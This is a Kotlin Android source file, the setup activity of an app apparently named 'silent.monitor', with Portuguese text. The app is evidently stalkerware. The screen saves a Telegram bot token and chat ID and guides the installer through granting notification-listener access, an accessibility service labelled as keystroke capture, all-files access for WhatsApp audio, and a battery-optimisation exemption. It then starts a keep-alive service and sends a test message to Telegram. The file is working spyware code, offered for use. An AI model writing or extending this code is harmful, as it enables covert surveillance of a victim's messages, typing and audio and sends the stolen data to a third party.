package com.silent.monitor

import android.app.Activity
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.text.InputType
import android.view.WindowManager
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import android.widget.Toast

class MainActivity : Activity() {

    private lateinit var status: TextView
    private lateinit var tokenInput: EditText
    private lateinit var chatIdInput: EditText

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        // Pede a permissão de notificações AGORA (Android 13+), durante a configuração,
        // para não deixar o sistema mostrar um popup aleatório depois.
        if (android.os.Build.VERSION.SDK_INT >= 33 &&
            !getSystemService(android.app.NotificationManager::class.java).areNotificationsEnabled()) {
            requestPermissions(arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1)
        }
        window.setSoftInputMode(WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE)

        val pad = (16 * resources.displayMetrics.density).toInt()
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(pad, pad + 60, pad, pad)
        }

        fun header(t: String) = TextView(this).apply {
            text = t
            textSize = 15f
            setPadding(0, pad, 0, pad / 2)
            setTypeface(typeface, android.graphics.Typeface.BOLD)
        }

        fun button(label: String, action: () -> Unit) = Button(this).apply {
            text = label
            isAllCaps = false
            setOnClickListener { action() }
        }

        root.addView(header("Configuração (faça uma vez):"))

        tokenInput = EditText(this).apply {
            hint = "Token do bot (BotFather)"
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
        }
        chatIdInput = EditText(this).apply {
            hint = "Seu Chat ID"
            inputType = InputType.TYPE_CLASS_NUMBER
        }
        root.addView(tokenInput)
        root.addView(chatIdInput)
        root.addView(button("Salvar configuração") {
            TelegramSender.prefs(this@MainActivity).edit()
                .putString("token", tokenInput.text.toString().trim())
                .putString("chatId", chatIdInput.text.toString().trim())
                .apply()
            Toast.makeText(this, "Configuração salva", Toast.LENGTH_SHORT).show()
        })

        root.addView(header("Ative na ordem (cada botão abre a tela certa):"))
        root.addView(button("1. Permitir notificações") {
            startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
        })
        root.addView(button("2. Ativar acessibilidade (captura de digitação)") {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        })
        root.addView(button("3. Acesso a todos os arquivos (áudios do WhatsApp)") {
            try {
                val i = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName"))
                startActivity(i)
            } catch (_: Exception) {
                startActivity(Intent(Settings.ACTION_SETTINGS))
            }
        })
        root.addView(button("4. Bateria sem restrição (essencial!)") {
            try {
                val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName"))
                startActivity(i)
            } catch (_: Exception) {
                startActivity(Intent(Settings.ACTION_SETTINGS))
            }
        })

        root.addView(header("Teste:"))
        root.addView(button("Enviar mensagem de teste para o Telegram") {
            TelegramSender.sendText(this, "✅ Monitoramento funcionando! ${java.text.SimpleDateFormat("dd/MM HH:mm").format(java.util.Date())}")
        })

        status = TextView(this).apply { textSize = 13f; setPadding(0, pad, 0, 0) }
        root.addView(status)

        setContentView(ScrollView(this).apply { addView(root) })
    }

    override fun onResume() {
        super.onResume()
        tokenInput.setText(TelegramSender.prefs(this).getString("token", ""))
        chatIdInput.setText(TelegramSender.prefs(this).getString("chatId", ""))
        updateStatus()
        startForegroundService(Intent(this, KeepAliveService::class.java))
    }

    private fun updateStatus() {
        val notifOk = Settings.Secure.getString(contentResolver,
            "enabled_notification_listeners")?.contains(packageName) == true
        val a11yOk = try {
            // FEEDBACK_ALL_MASK: com 0 a lista voltava vazia sempre e o status
            // marcava PENDENTE mesmo com o serviço ativo no Samsung
            (getSystemService(ACCESSIBILITY_SERVICE) as AccessibilityManager)
                .getEnabledAccessibilityServiceList(android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
                .any { it.id.contains(packageName) }
        } catch (_: Exception) { false }
        val filesOk = android.os.Environment.isExternalStorageManager()
        val pm = getSystemService(POWER_SERVICE) as android.os.PowerManager
        val batteryOk = pm.isIgnoringBatteryOptimizations(packageName)
        val cfgOk = TelegramSender.configured(this)
        status.text = buildString {
            appendLine(if (cfgOk) "✅ Configuração salva" else "❌ Salve o token e o chat ID")
            appendLine(if (notifOk) "✅ Notificações: ativo" else "❌ Notificações: PENDENTE")
            appendLine(if (a11yOk) "✅ Digitação: ativo" else "❌ Acessibilidade: PENDENTE")
            appendLine(if (filesOk) "✅ Arquivos: permitido" else "❌ Acesso a arquivos: PENDENTE")
            appendLine("${if (batteryOk) "✅" else "❌"} Bateria sem restrição")
        }
    }
}
